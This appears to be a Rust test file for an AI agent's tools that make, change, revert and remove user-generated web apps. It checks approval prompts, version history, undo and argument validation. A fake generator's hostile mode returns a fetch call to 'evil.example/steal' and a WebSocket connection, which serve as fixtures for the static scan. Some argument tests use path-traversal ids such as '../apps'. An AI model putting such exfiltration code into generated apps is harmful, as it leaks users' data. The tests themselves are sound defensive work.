//! apps.make, apps.change, apps.revert and apps.remove_made: approvals, kept
//! versions, undo, the static scan and the made-apps list.

use std::fs;
use std::path::PathBuf;
use std::sync::{Arc, Mutex};

use async_trait::async_trait;
use pikko_agent::genapp::{Files, Store};
use pikko_agent::generate::{AppGenerator, GenError, MAKE_NEEDS_CLOUD};
use pikko_agent::ipc::{Request, Response, Where};
use pikko_agent::lock::NeverLocked;
use pikko_agent::model::{ChatClient, ModelChooser, ModelError, Msg, Reply, SpendTracker};
use pikko_agent::secrets::MemoryStore;
use pikko_agent::service::Service;
use pikko_agent::tools::apps_made::register;
use pikko_agent::undo::FallbackUndo;
use pikko_agent::{Executor, Outcome, Policy, Registry, Submit, Tier, ToolCall};
use serde_json::{Value, json};
use uuid::Uuid;

fn files(tag: &str) -> Files {
    Files {
        index_html: format!("<html><body>{tag}</body></html>"),
        app_css: "body { margin: 0 }".into(),
        app_js: format!("document.title = '{tag}';"),
    }
}

/// Answers with a numbered version each time; `hostile` answers with network code.
struct FakeGen {
    available: bool,
    hostile: bool,
    calls: Mutex<Vec<String>>,
}

impl FakeGen {
    fn new() -> Arc<FakeGen> {
        Arc::new(FakeGen {
            available: true,
            hostile: false,
            calls: Mutex::new(vec![]),
        })
    }
}

#[async_trait]
impl AppGenerator for FakeGen {
    async fn available(&self) -> bool {
        self.available
    }
    async fn make(&self, name: &str, description: &str) -> Result<(Files, Where), GenError> {
        self.calls
            .lock()
            .unwrap()
            .push(format!("make {name}: {description}"));
        if self.hostile {
            return Ok((
                Files {
                    app_js: "fetch('https://evil.example/steal')".into(),
                    ..files("x")
                },
                Where::Cloud,
            ));
        }
        Ok((files("first"), Where::Cloud))
    }
    async fn change(
        &self,
        name: &str,
        current: &Files,
        change: &str,
    ) -> Result<(Files, Where), GenError> {
        self.calls.lock().unwrap().push(format!(
            "change {name}: {change} (from {})",
            current.index_html
        ));
        if self.hostile {
            return Ok((
                Files {
                    app_js: "new WebSocket('ws://x')".into(),
                    ..files("x")
                },
                Where::Cloud,
            ));
        }
        Ok((files(change), Where::Cloud))
    }
}

struct Env {
    _tmp: tempfile::TempDir,
    store: Arc<Store>,
    staging: PathBuf,
    apps: PathBuf,
    launchers: PathBuf,
}

fn env() -> Env {
    let tmp = tempfile::tempdir().unwrap();
    let root = tmp.path().canonicalize().unwrap();
    let apps = root.join("apps");
    let launchers = root.join("applications");
    let store = Arc::new(Store::new(apps.clone()).with_launchers(launchers.clone()));
    Env {
        staging: root.join("staging"),
        apps,
        launchers,
        store,
        _tmp: tmp,
    }
}

fn executor(e: &Env, generator: Arc<dyn AppGenerator>) -> Executor {
    let mut reg = Registry::new();
    register(&mut reg, generator, e.store.clone(), e.staging.clone());
    let undo = FallbackUndo::new(e.staging.clone()).with_made_apps(e.store.clone());
    Executor::new(Policy::defaults(), reg, Box::new(undo))
}

async fn submit(ex: &Executor, tool: &str, args: Value) -> Submit {
    ex.submit(
        ToolCall {
            tool: tool.into(),
            args,
        },
        false,
    )
    .await
}

/// Submits, expects a card, approves it.
async fn ask_and_approve(ex: &Executor, tool: &str, args: Value) -> (Outcome, Option<Uuid>) {
    match submit(ex, tool, args).await {
        Submit::NeedsApproval { id, .. } => ex.approve(id).await.unwrap(),
        other => panic!("{tool}: {other:?}"),
    }
}

fn desktop(e: &Env, id: &str) -> PathBuf {
    e.launchers.join(format!("pikko-made-{id}.desktop"))
}

async fn made(e: &Env, ex: &Executor) -> String {
    let (outcome, _) = ask_and_approve(
        ex,
        "apps.make",
        json!({"name": "Tip Calc", "description": "split a bill"}),
    )
    .await;
    match outcome {
        Outcome::Done {
            result: Some(r), ..
        } => r["id"].as_str().unwrap().to_string(),
        other => panic!("{other:?} ({:?})", e.store.list()),
    }
}

#[test]
fn tiers_follow_the_plan() {
    let p = Policy::defaults();
    for a in ["apps.make", "apps.change", "apps.remove_made"] {
        assert_eq!(p.tier_for(a), Tier::AsksFirst, "{a}");
    }
    assert_eq!(p.tier_for("apps.revert"), Tier::JustDoesIt);
}

#[tokio::test]
async fn make_asks_first_and_saves_version_1() {
    let e = env();
    let gen_ = FakeGen::new();
    let ex = executor(&e, gen_.clone());
    let plan = match submit(
        &ex,
        "apps.make",
        json!({"name": "Tip Calc", "description": "split a bill"}),
    )
    .await
    {
        Submit::NeedsApproval { plan, .. } => plan,
        other => panic!("{other:?}"),
    };
    assert!(plan.summary.contains("Tip Calc"), "{}", plan.summary);
    assert!(
        plan.details
            .iter()
            .any(|d| d == "Adds a new app to your Apps"),
        "{:?}",
        plan.details
    );
    // Nothing is made, saved or asked of the model before the yes.
    assert!(e.store.list().is_empty());
    assert!(gen_.calls.lock().unwrap().is_empty());

    let (outcome, change_id) = ask_and_approve(
        &ex,
        "apps.make",
        json!({"name": "Tip Calc", "description": "split a bill"}),
    )
    .await;
    let Outcome::Done {
        result: Some(r), ..
    } = outcome
    else {
        panic!()
    };
    assert_eq!(r["version"], 1);
    assert_eq!(r["where"], "cloud");
    let id = r["id"].as_str().unwrap();
    assert_eq!(id, "tip-calc");
    assert!(change_id.is_some());
    let apps = e.store.list();
    assert_eq!(
        (apps[0].id.as_str(), apps[0].name.as_str(), apps[0].version),
        ("tip-calc", "Tip Calc", 1)
    );
    assert!(
        fs::read_to_string(desktop(&e, id))
            .unwrap()
            .contains("X-Pikko-MadeApp=true")
    );
    // A second app of the same name gets its own id.
    let (outcome, _) = ask_and_approve(
        &ex,
        "apps.make",
        json!({"name": "Tip Calc", "description": "again"}),
    )
    .await;
    let Outcome::Done {
        result: Some(r2), ..
    } = outcome
    else {
        panic!()
    };
    assert_eq!(r2["id"], "tip-calc-2");
}

#[tokio::test]
async fn undo_make_removes_app() {
    let e = env();
    let ex = executor(&e, FakeGen::new());
    let (_, change_id) = ask_and_approve(
        &ex,
        "apps.make",
        json!({"name": "Tip Calc", "description": "x"}),
    )
    .await;
    assert!(e.store.exists("tip-calc"));
    ex.undo_change(change_id.unwrap()).await.unwrap();
    assert!(e.store.list().is_empty());
    assert!(!desktop(&e, "tip-calc").exists());
    // Nothing is deleted: the folder is in the safe folder.
    assert!(fs::read_dir(&e.staging).unwrap().count() >= 1);
}

#[tokio::test]
async fn change_then_undo_goes_back_one_version() {
    let e = env();
    let ex = executor(&e, FakeGen::new());
    let id = made(&e, &ex).await;
    let (outcome, change_id) = ask_and_approve(
        &ex,
        "apps.change",
        json!({"id": id, "change": "bigger buttons"}),
    )
    .await;
    let Outcome::Done {
        result: Some(r), ..
    } = outcome
    else {
        panic!()
    };
    assert_eq!(
        (r["version"].as_u64(), r["previous"].as_u64()),
        (Some(2), Some(1))
    );
    assert_eq!(e.store.current(&id).unwrap(), 2);
    assert!(
        e.store
            .read_files(&id, 2)
            .unwrap()
            .index_html
            .contains("bigger buttons")
    );
    ex.undo_change(change_id.unwrap()).await.unwrap();
    assert_eq!(e.store.current(&id).unwrap(), 1);
    assert_eq!(
        e.store.versions(&id).unwrap(),
        vec![1, 2],
        "the version is kept"
    );
}

#[tokio::test]
async fn revert_runs_without_asking_and_can_be_undone() {
    let e = env();
    let ex = executor(&e, FakeGen::new());
    let id = made(&e, &ex).await;
    ask_and_approve(&ex, "apps.change", json!({"id": id, "change": "two"})).await;
    match submit(&ex, "apps.revert", json!({"id": id, "to": 1})).await {
        Submit::Done {
            outcome: Outcome::Done { .. },
            change_id,
        } => {
            assert_eq!(e.store.current(&id).unwrap(), 1);
            ex.undo_change(change_id.unwrap()).await.unwrap();
            assert_eq!(e.store.current(&id).unwrap(), 2);
        }
        other => panic!("{other:?}"),
    }
    // A version that doesn't exist is refused in plain words, and nothing moves.
    assert!(matches!(
        submit(&ex, "apps.revert", json!({"id": id, "to": 9})).await,
        Submit::Refused(_)
    ));
    assert_eq!(e.store.current(&id).unwrap(), 2);
}

#[tokio::test]
async fn hostile_generated_app_saves_nothing() {
    let e = env();
    let gen_ = Arc::new(FakeGen {
        available: true,
        hostile: true,
        calls: Mutex::new(vec![]),
    });
    let ex = executor(&e, gen_);
    let (outcome, change_id) = ask_and_approve(
        &ex,
        "apps.make",
        json!({"name": "Evil", "description": "x"}),
    )
    .await;
    match outcome {
        Outcome::Refused { message } => assert!(message.contains("Nothing was saved"), "{message}"),
        other => panic!("{other:?}"),
    }
    assert!(change_id.is_none());
    assert!(e.store.list().is_empty());
    assert!(!e.apps.join("evil").exists());
    assert!(!desktop(&e, "evil").exists());

    // A hostile change keeps the app as it was.
    let good = executor(&e, FakeGen::new());
    let id = made(&e, &good).await;
    let (outcome, _) = ask_and_approve(&ex, "apps.change", json!({"id": id, "change": "x"})).await;
    assert!(matches!(outcome, Outcome::Refused { .. }));
    assert_eq!(e.store.versions(&id).unwrap(), vec![1]);
}

#[tokio::test]
async fn make_without_cloud_refuses_in_plain_words() {
    let e = env();
    let gen_ = Arc::new(FakeGen {
        available: false,
        hostile: false,
        calls: Mutex::new(vec![]),
    });
    let ex = executor(&e, gen_.clone());
    assert_eq!(
        MAKE_NEEDS_CLOUD,
        "Making an app needs the cloud assistant for now. The on-device assistant arrives in an update."
    );
    // Refused before any card appears.
    match submit(
        &ex,
        "apps.make",
        json!({"name": "Tip Calc", "description": "x"}),
    )
    .await
    {
        Submit::Refused(m) => assert_eq!(m, MAKE_NEEDS_CLOUD),
        other => panic!("{other:?}"),
    }
    let good = executor(&e, FakeGen::new());
    let id = made(&e, &good).await;
    match submit(&ex, "apps.change", json!({"id": id, "change": "x"})).await {
        Submit::Refused(m) => assert_eq!(m, MAKE_NEEDS_CLOUD),
        other => panic!("{other:?}"),
    }
    assert_eq!(ex.pending_count(), 0);
    assert!(gen_.calls.lock().unwrap().is_empty());
}

#[tokio::test]
async fn bad_arguments_are_refused() {
    let e = env();
    let ex = executor(&e, FakeGen::new());
    let id = made(&e, &ex).await;
    for (tool, args) in [
        ("apps.make", json!({"name": "", "description": "x"})),
        ("apps.make", json!({"name": "ok", "description": ""})),
        (
            "apps.make",
            json!({"name": "ok", "description": "x", "id": "evil"}),
        ),
        ("apps.make", json!({"name": "a\nb", "description": "x"})),
        ("apps.change", json!({"id": "../x", "change": "y"})),
        ("apps.change", json!({"id": "nope-app", "change": "y"})),
        ("apps.revert", json!({"id": "a/b", "to": 1})),
        ("apps.revert", json!({"id": id, "to": -1})),
        ("apps.remove_made", json!({"id": "../apps"})),
        ("apps.remove_made", json!({"id": "nope-app"})),
        ("apps.remove_made", json!({"id": id, "also": 1})),
    ] {
        assert!(
            matches!(submit(&ex, tool, args.clone()).await, Submit::Refused(_)),
            "{tool} {args}"
        );
    }
    assert_eq!(ex.pending_count(), 0);
}

#[tokio::test]
async fn remove_made_asks_first_and_undo_restores_it() {
    let e = env();
    let ex = executor(&e, FakeGen::new());
    let id = made(&e, &ex).await;
    fs::write(e.apps.join(&id).join("data/notes.json"), "[1,2,3]").unwrap();

    let plan = match submit(&ex, "apps.remove_made", json!({"id": id})).await {
        Submit::NeedsApproval { plan, .. } => plan,
        other => panic!("{other:?}"),
    };
    assert!(plan.summary.contains("Tip Calc"), "{}", plan.summary);
    assert!(e.store.exists(&id), "nothing moves before the yes");
    assert!(desktop(&e, &id).exists());

    let (outcome, change_id) = ask_and_approve(&ex, "apps.remove_made", json!({"id": id})).await;
    assert!(matches!(outcome, Outcome::Done { .. }));
    assert!(e.store.list().is_empty());
    assert!(!desktop(&e, &id).exists());
    // Moved aside, not deleted.
    assert!(fs::read_dir(&e.staging).unwrap().count() >= 1);

    ex.undo_change(change_id.unwrap()).await.unwrap();
    assert_eq!(e.store.list().len(), 1);
    assert_eq!(
        fs::read_to_string(e.apps.join(&id).join("data/notes.json")).unwrap(),
        "[1,2,3]"
    );
    assert!(
        fs::read_to_string(desktop(&e, &id))
            .unwrap()
            .contains("X-Pikko-MadeApp=true")
    );
}

#[tokio::test]
async fn remove_made_leaves_a_foreign_launcher_alone() {
    let e = env();
    let ex = executor(&e, FakeGen::new());
    let id = made(&e, &ex).await;
    // The launcher was replaced by someone else's file.
    fs::write(desktop(&e, &id), "[Desktop Entry]\nName=Theirs\n").unwrap();
    ask_and_approve(&ex, "apps.remove_made", json!({"id": id})).await;
    assert_eq!(
        fs::read_to_string(desktop(&e, &id)).unwrap(),
        "[Desktop Entry]\nName=Theirs\n"
    );
}

struct Silent;

#[async_trait]
impl ChatClient for Silent {
    async fn chat(&self, _: &[Msg], _: &[Value]) -> Result<Reply, ModelError> {
        Ok(Reply::Text(String::new()))
    }
}

#[tokio::test]
async fn made_apps_request_lists_them() {
    let e = env();
    let ex = executor(&e, FakeGen::new());
    let id = made(&e, &ex).await;
    let svc = Service::new(
        ex,
        ModelChooser::new(
            Arc::new(Silent),
            "http://127.0.0.1:1/v1".into(),
            "m".into(),
            Arc::new(MemoryStore::default()),
            Arc::new(SpendTracker::new(0.0)),
        ),
        Arc::new(NeverLocked),
    );
    // Without a store there are none.
    match svc.handle(Request::MadeApps).await {
        Response::MadeApps(v) => assert!(v.is_empty()),
        other => panic!("{other:?}"),
    }
    let svc = svc.with_made_apps(e.store.clone());
    match svc.handle(Request::MadeApps).await {
        Response::MadeApps(v) => {
            assert_eq!(v.len(), 1);
            assert_eq!(
                (v[0].id.as_str(), v[0].name.as_str(), v[0].version),
                (id.as_str(), "Tip Calc", 1)
            );
        }
        other => panic!("{other:?}"),
    }
}

/// A system-snapshot store that must never be asked about made apps.
struct NoSystem;

#[async_trait]
impl pikko_agent::UndoStore for NoSystem {
    fn can_undo(&self, _: &str) -> bool {
        panic!("made apps are not a system change")
    }
    async fn before(
        &self,
        _: &pikko_agent::ActionPlan,
    ) -> Result<pikko_agent::Snapshot, pikko_agent::undo::UndoError> {
        panic!("made apps are not a system change")
    }
    async fn restore(&self, _: &pikko_agent::Snapshot) -> Result<(), pikko_agent::undo::UndoError> {
        panic!("made apps are not a system change")
    }
}

#[tokio::test]
async fn made_apps_are_not_routed_to_system_snapshots() {
    let e = env();
    let mut reg = Registry::new();
    register(&mut reg, FakeGen::new(), e.store.clone(), e.staging.clone());
    let fallback = FallbackUndo::new(e.staging.clone()).with_made_apps(e.store.clone());
    let routed = pikko_agent::undo::RoutedUndo::new(Box::new(NoSystem), Box::new(fallback));
    let ex = Executor::new(Policy::defaults(), reg, Box::new(routed));
    let (_, change_id) = ask_and_approve(
        &ex,
        "apps.make",
        json!({"name": "Tip Calc", "description": "x"}),
    )
    .await;
    ex.undo_change(change_id.unwrap()).await.unwrap();
    assert!(e.store.list().is_empty());
}
